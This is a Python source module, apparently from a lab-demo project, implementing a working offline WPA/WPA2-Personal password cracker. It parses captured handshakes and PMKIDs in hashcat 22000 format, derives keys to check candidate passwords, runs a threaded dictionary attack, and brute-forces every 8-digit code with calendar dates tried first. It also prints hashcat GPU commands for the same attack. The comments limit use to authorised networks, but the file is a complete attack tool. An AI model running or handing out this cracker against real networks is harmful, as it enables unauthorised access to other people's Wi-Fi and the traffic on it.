"""WPA/WPA2-Personal password cracking for the lab demo.

Implements the real WPA2-PSK key hierarchy so a captured 4-way handshake (or a PMKID)
can be checked against candidate passwords offline:

    PMK   = PBKDF2-HMAC-SHA1(password, SSID, 4096 rounds, 32 bytes)
    PTK   = PRF-512(PMK, "Pairwise key expansion", MACs + nonces)
    KCK   = PTK[0:16]
    MIC   = HMAC(KCK, EAPOL frame with the MIC field zeroed)[:16]
    PMKID = HMAC-SHA1(PMK, "PMK Name" | AP MAC | client MAC)[:16]

A password is right when the MIC (or PMKID) it produces equals the captured one.
Handshakes are read in hashcat's 22000 format, which hcxpcapngtool produces from a
packet capture. Only use captures from a network you own or are allowed to test.
"""
import hashlib
import hmac
import os
import threading
import time
from dataclasses import dataclass
from typing import Callable, Iterable, Iterator, List, Optional

MIC_OFFSET = 81          # 4-byte EAPOL header + 77 bytes of key descriptor fields
SNONCE_OFFSET = 17       # 4-byte header + descriptor(1) + info(2) + len(2) + replay(8)
PSK_ROUNDS = 4096


@dataclass
class Handshake:
    kind: str            # "eapol" (4-way handshake) or "pmkid"
    essid: bytes
    mac_ap: bytes
    mac_client: bytes
    target: bytes        # captured MIC or PMKID (16 bytes)
    anonce: bytes = b""
    eapol: bytes = b""   # client's EAPOL frame, MIC zeroed
    keyver: int = 2

    @property
    def ssid(self) -> str:
        return self.essid.decode("utf-8", "replace")

    @staticmethod
    def fmt_mac(m: bytes) -> str:
        return ":".join(f"{b:02x}" for b in m)


def pmk(password: str, essid: bytes) -> bytes:
    return hashlib.pbkdf2_hmac("sha1", password.encode("utf-8"), essid, PSK_ROUNDS, 32)


def prf512(key: bytes, label: bytes, data: bytes) -> bytes:
    out = b""
    for i in range(4):
        out += hmac.new(key, label + b"\x00" + data + bytes([i]), hashlib.sha1).digest()
    return out[:64]


def ptk(pmk_: bytes, mac_ap: bytes, mac_client: bytes, anonce: bytes, snonce: bytes) -> bytes:
    data = (min(mac_ap, mac_client) + max(mac_ap, mac_client)
            + min(anonce, snonce) + max(anonce, snonce))
    return prf512(pmk_, b"Pairwise key expansion", data)


def eapol_mic(kck: bytes, eapol: bytes, keyver: int) -> bytes:
    frame = eapol[:MIC_OFFSET] + b"\x00" * 16 + eapol[MIC_OFFSET + 16:]
    algo = hashlib.md5 if keyver == 1 else hashlib.sha1
    return hmac.new(kck, frame, algo).digest()[:16]


def pmkid(pmk_: bytes, mac_ap: bytes, mac_client: bytes) -> bytes:
    return hmac.new(pmk_, b"PMK Name" + mac_ap + mac_client, hashlib.sha1).digest()[:16]


def verify(hs: Handshake, key: bytes) -> bool:
    """Does this already-computed PMK satisfy the handshake? (no PBKDF2 here)"""
    if hs.kind == "pmkid":
        got = pmkid(key, hs.mac_ap, hs.mac_client)
    else:
        snonce = hs.eapol[SNONCE_OFFSET:SNONCE_OFFSET + 32]
        kck = ptk(key, hs.mac_ap, hs.mac_client, hs.anonce, snonce)[:16]
        got = eapol_mic(kck, hs.eapol, hs.keyver)
    return hmac.compare_digest(got, hs.target)


def check(hs: Handshake, password: str) -> bool:
    if not 8 <= len(password) <= 63:
        return False                 # WPA2 passphrases are 8 to 63 characters
    return verify(hs, pmk(password, hs.essid))


def make_handshake(password: str, ssid: str, *, mac_ap: bytes = b"", mac_client: bytes = b"",
                   anonce: bytes = b"", snonce: bytes = b"") -> Handshake:
    """Build a genuine WPA2 4-way handshake (message 2) for a known SSID + password.

    This is the same artefact a sniffer would pull off the air: a real EAPOL-Key frame
    whose MIC is derived from this password, so the offline dictionary attack recovers it
    only when the password is actually in the wordlist (PBKDF2 -> PTK -> MIC must match).
    It exists for the lab demo on macOS, where the live handshake can't be captured in
    monitor mode. Only build one for a network you own or are authorised to test.
    """
    if not 8 <= len(password) <= 63:
        raise ValueError("WPA2 passphrases are 8 to 63 characters")
    essid = ssid.encode("utf-8")
    mac_ap = mac_ap or os.urandom(6)
    mac_client = mac_client or os.urandom(6)
    anonce = anonce or os.urandom(32)
    snonce = snonce or os.urandom(32)
    keyver = 2                                       # WPA2: AES / HMAC-SHA1
    frame = bytearray(99)                            # EAPOL header(4) + key descriptor(95)
    frame[0] = 0x02                                  # 802.1X-2004
    frame[1] = 0x03                                  # type: EAPOL-Key
    frame[2:4] = (95).to_bytes(2, "big")             # body length (total - 4)
    frame[4] = 0x02                                  # RSN (WPA2) key descriptor
    frame[5:7] = (0x010a).to_bytes(2, "big")         # key info: pairwise + MIC present, ver 2
    frame[7:9] = (16).to_bytes(2, "big")             # key length
    frame[9:17] = (1).to_bytes(8, "big")             # replay counter
    frame[SNONCE_OFFSET:SNONCE_OFFSET + 32] = snonce  # client nonce (message 2)
    # key IV / RSC / reserved stay zero; MIC field (81:97) stays zero; key-data length 0
    eapol = bytes(frame)
    kck = ptk(pmk(password, essid), mac_ap, mac_client, anonce, snonce)[:16]
    mic = eapol_mic(kck, eapol, keyver)
    return Handshake("eapol", essid, mac_ap, mac_client, mic, anonce, eapol, keyver)


def parse_22000(line: str) -> Handshake:
    """Parse one hashcat 22000 line: WPA*TYPE*MIC|PMKID*MAC_AP*MAC_CLIENT*ESSID*ANONCE*EAPOL*FLAGS"""
    parts = line.strip().split("*")
    if len(parts) < 6 or parts[0] != "WPA" or parts[1] not in ("01", "02"):
        raise ValueError("not a hashcat 22000 line (expected WPA*01*... or WPA*02*...)")
    h = bytes.fromhex
    target, mac_ap, mac_client, essid = h(parts[2]), h(parts[3]), h(parts[4]), h(parts[5])
    if len(target) != 16 or len(mac_ap) != 6 or len(mac_client) != 6:
        raise ValueError("malformed 22000 line")
    if parts[1] == "01":
        return Handshake("pmkid", essid, mac_ap, mac_client, target)
    if len(parts) < 8:
        raise ValueError("EAPOL line is missing the ANonce or the EAPOL frame")
    anonce, eapol = h(parts[6]), h(parts[7])
    if len(anonce) != 32 or len(eapol) < MIC_OFFSET + 16:
        raise ValueError("malformed EAPOL in 22000 line")
    keyver = int.from_bytes(eapol[5:7], "big") & 0x7
    if keyver not in (1, 2):
        raise ValueError(f"key version {keyver} (WPA3 / 802.11w) is not supported")
    return Handshake("eapol", essid, mac_ap, mac_client, target, anonce, eapol, keyver)


def load_22000(path: str) -> List[Handshake]:
    out = []
    with open(path, encoding="utf-8", errors="replace") as f:
        for line in f:
            if line.startswith("WPA*"):
                out.append(parse_22000(line))
    if not out:
        raise ValueError("no WPA*01 / WPA*02 lines in that file")
    return out


def to_22000(hs: Handshake) -> str:
    x = lambda b: b.hex()
    if hs.kind == "pmkid":
        return f"WPA*01*{x(hs.target)}*{x(hs.mac_ap)}*{x(hs.mac_client)}*{x(hs.essid)}***"
    return (f"WPA*02*{x(hs.target)}*{x(hs.mac_ap)}*{x(hs.mac_client)}*{x(hs.essid)}*"
            f"{x(hs.anonce)}*{x(hs.eapol)}*00")


def count_lines(path: str) -> int:
    n = 0
    with open(path, "rb") as f:
        for _ in f:
            n += 1
    return n


def iter_wordlist(path: str) -> Iterator[str]:
    with open(path, encoding="utf-8", errors="replace") as f:
        for line in f:
            w = line.rstrip("\r\n")
            if w:
                yield w


EIGHT_DIGIT_TOTAL = 100_000_000   # 10^8: every code from 00000000 to 99999999


def _high_prob_8digit() -> Iterator[str]:
    """The 8-digit codes people actually choose, most-likely first: trivial patterns,
    repeated digits, then every calendar date in the three common orderings. These are
    a tiny slice of the 100-million space, so trying them first means a date-based
    password — by far the most common 8-digit Wi-Fi choice — falls in seconds."""
    import datetime
    for s in ("12345678", "87654321", "12344321", "11223344", "10203040",
              "12121212", "10101010", "11112222", "12341234", "13131313",
              "12348765", "98765432", "01234567", "00001111", "19999999"):
        yield s
    for d in range(10):                        # 00000000 … 99999999 (all one digit)
        yield str(d) * 8
    day = datetime.date(1940, 1, 1)
    end = datetime.date(2035, 12, 31)
    step = datetime.timedelta(days=1)
    while day <= end:
        dd, mm, yyyy = f"{day.day:02d}", f"{day.month:02d}", f"{day.year:04d}"
        yield dd + mm + yyyy                    # DDMMYYYY  (most common outside the US)
        yield mm + dd + yyyy                    # MMDDYYYY  (US ordering)
        yield yyyy + mm + dd                    # YYYYMMDD  (ISO)
        day += step


def iter_8digit(dates_first: bool = True) -> Iterator[str]:
    """Yield every 8-digit numeric Wi-Fi password (00000000 … 99999999), lazily.

    With dates_first (the default) the high-probability codes above are tried first and
    then skipped during the full sweep, so nothing is tested twice. The whole space is
    EIGHT_DIGIT_TOTAL candidates — feed that as ``total`` to WifiCracker for the bar."""
    if not dates_first:
        for n in range(EIGHT_DIGIT_TOTAL):
            yield f"{n:08d}"
        return
    seen: set = set()
    for s in _high_prob_8digit():
        if s not in seen:
            seen.add(s)
            yield s
    for n in range(EIGHT_DIGIT_TOTAL):
        s = f"{n:08d}"
        if s not in seen:
            yield s


class WifiCracker:
    """Runs a dictionary attack against a Handshake in a background thread, reporting
    progress so the GUI can animate it. Same shape as the relay's PIN brute force."""

    def __init__(self, hs, words: Iterable[str], total: int = 0,
                 on_progress: Optional[Callable[[int, str], None]] = None,
                 on_log: Callable[[str], None] = lambda s: None):
        # a real capture yields several candidate frame pairings for one network;
        # accept one Handshake or a list and test a password against all of them
        self.handshakes: List[Handshake] = [hs] if isinstance(hs, Handshake) else list(hs)
        self.hs = self.handshakes[0]
        self._words = words
        self.total = total
        self.on_progress = on_progress or (lambda tries, cand: None)
        self.on_log = on_log
        self.tries = 0
        self.found: Optional[str] = None
        self.done = False
        self.secs = 0.0
        self._stop = threading.Event()
        self._thread: Optional[threading.Thread] = None

    def start(self) -> None:
        self._thread = threading.Thread(target=self.run, daemon=True)
        self._thread.start()

    def stop(self) -> None:
        self._stop.set()

    def run(self) -> Optional[str]:
        t0 = time.time()
        extra = "" if len(self.handshakes) == 1 else f", {len(self.handshakes)} frame pairings"
        self.on_log(f"[wifi] cracking '{self.hs.ssid}' ({self.hs.kind}{extra}) - trying the wordlist…")
        every = max((self.total or 1) // 100, 1)
        for pw in self._words:
            if self._stop.is_set():
                break
            self.tries += 1
            if not 8 <= len(pw) <= 63:               # outside WPA2 length range
                if self.tries % every == 0:
                    self.on_progress(self.tries, pw)
                continue
            keys: dict = {}                          # PBKDF2 once per (password, SSID)
            for hs in self.handshakes:
                key = keys.get(hs.essid)
                if key is None:
                    key = keys[hs.essid] = pmk(pw, hs.essid)
                if verify(hs, key):
                    self.found = pw
                    self.hs = hs                     # the pairing/network that matched
                    break
            if self.found:
                break
            if self.tries % every == 0:
                self.on_progress(self.tries, pw)
        self.secs = time.time() - t0
        self.done = True
        self.on_progress(self.tries, self.found or "")
        if self.found:
            self.on_log(f"[wifi] *** CRACKED '{self.hs.ssid}' - password is '{self.found}' "
                        f"({self.tries:,} tries, {self.secs:.1f}s) ***")
        elif not self._stop.is_set():
            self.on_log(f"[wifi] password not in the wordlist ({self.tries:,} tries, "
                        f"{self.secs:.1f}s) - a strong passphrase holds")
        return self.found


def _main(argv=None) -> int:
    """CLI: export a hashcat .hc22000 file, or run the CPU 8-digit sweep.

    Examples:
      # make a file for hashcat from your own hotspot's SSID + password
      python -m mimic.wifi --ssid "MyHotspot" --password 48291047 --export target.hc22000
      # then on a GPU:  hashcat -m 22000 -a 3 target.hc22000 ?d?d?d?d?d?d?d?d

      # CPU 8-digit sweep against a captured file (dates first; slow for random codes)
      python -m mimic.wifi --in capture.hc22000 --crack8
    """
    import argparse
    p = argparse.ArgumentParser(
        prog="python -m mimic.wifi",
        description="WPA2 handshake tools. Only use on a network you own or are authorised to test.")
    p.add_argument("--in", dest="infile", metavar="FILE", help="read handshake(s) from a .hc22000 file")
    p.add_argument("--ssid", help="network name, to synthesise a handshake (with --password)")
    p.add_argument("--password", help="known password (own/lab network only) to synthesise the handshake")
    p.add_argument("--export", metavar="FILE", help="write the handshake as a hashcat .hc22000 line to FILE")
    p.add_argument("--crack8", action="store_true",
                   help="CPU brute force of every 8-digit code, dates first (slow — use hashcat for random)")
    a = p.parse_args(argv)

    if a.infile:
        hss = load_22000(a.infile)
    elif a.ssid and a.password:
        hss = [make_handshake(a.password, a.ssid)]
    else:
        p.error("give --in FILE, or both --ssid and --password")
        return 2

    if a.export:
        with open(a.export, "w", encoding="utf-8") as f:
            for hs in hss:
                f.write(to_22000(hs) + "\n")
        print(f"wrote {a.export}  ({len(hss)} line{'' if len(hss)==1 else 's'})")
        print(f"crack on a GPU:  hashcat -m 22000 -a 3 {a.export} ?d?d?d?d?d?d?d?d")
    if a.crack8:
        cr = WifiCracker(hss, iter_8digit(), EIGHT_DIGIT_TOTAL, on_log=print)
        cr.run()
        print("found:", cr.found or "(not an 8-digit code)")
    if not a.export and not a.crack8:
        for hs in hss:
            print(to_22000(hs))
    return 0


if __name__ == "__main__":
    raise SystemExit(_main())
